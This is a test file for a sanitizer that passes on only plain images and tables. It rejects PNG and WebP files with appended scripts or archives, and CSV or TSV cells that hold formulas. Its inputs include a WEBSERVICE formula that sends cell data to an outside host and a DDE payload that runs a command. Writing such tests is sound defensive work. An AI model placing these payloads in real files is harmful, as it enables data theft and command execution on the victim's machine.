import { mkdtempSync, readdirSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, expect, it } from 'vitest';

import { takePlain } from './plainFiles';

const at = realpathSync(mkdtempSync(join(tmpdir(), 'plain-files-')));
afterAll(() => { rmSync(at, { recursive: true, force: true }); });
/** Those that go to the person. */
async function taken(files: Readonly<Record<string, Buffer | string>>): Promise<string[]> {
  const to = mkdtempSync(join(at, 'to-'));
  for (const [name, what] of Object.entries(files)) { writeFileSync(join(at, name), what); await takePlain(join(at, name), join(to, name), { forPerson: true }); }
  return readdirSync(to).sort();
}
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64'), SIGN = PNG.subarray(0, 8), END = PNG.subarray(-12), SCRIPT = Buffer.from('#!/bin/sh\necho hi\n');
const webp = (size: number, more = ''): Buffer => { const one = Buffer.from(`RIFF    WEBPVP8L${'.'.repeat(20)}${more}`); one.writeUInt32LE(size, 4); return one; };

it('hands over no picture that goes on as something else, or only begins as one', async () => {
  expect(await taken({ 'whole.png': PNG, 'tail.png': Buffer.concat([PNG, SCRIPT]), 'tail-and-end.png': Buffer.concat([PNG, SCRIPT, END]), 'sign.png': Buffer.concat([SIGN, SCRIPT]), 'blob.png': Buffer.concat([SIGN, Buffer.alloc(100_000, 0x41)]), 'cut.png': PNG.subarray(0, -6) })).toEqual(['whole.png']);
  expect(await taken({ 'whole.webp': webp(28), 'tail.webp': webp(28, 'PK and more') })).toEqual(['whole.webp']);
});

it('hands over no table with a cell that calls something, and every plain one', async () => {
  const far = `${'mug,12\n'.repeat(1_198_372)}mu`;
  expect(await taken({ 'send.csv': 'mug,=WEBSERVICE("http://x/"&A1)', 'quoted.csv': 'mug;"=1+HYPERLINK (A1)"', 'start.tsv': "mug\t@SUM(1)\n-2+3+cmd|' /c calc'!A0", 'far.csv': `${far},=IMAGE(A1)\n` })).toEqual([]);
  expect(await taken({ 'prices.csv': 'mug,-5,+49 (30) 1234,@shop,=A1+B2\n"- Cup (large)",12\nnet|gross,f(x)\n', 'note.txt': '=SUM(A1)' })).toEqual(['note.txt', 'prices.csv']);
});
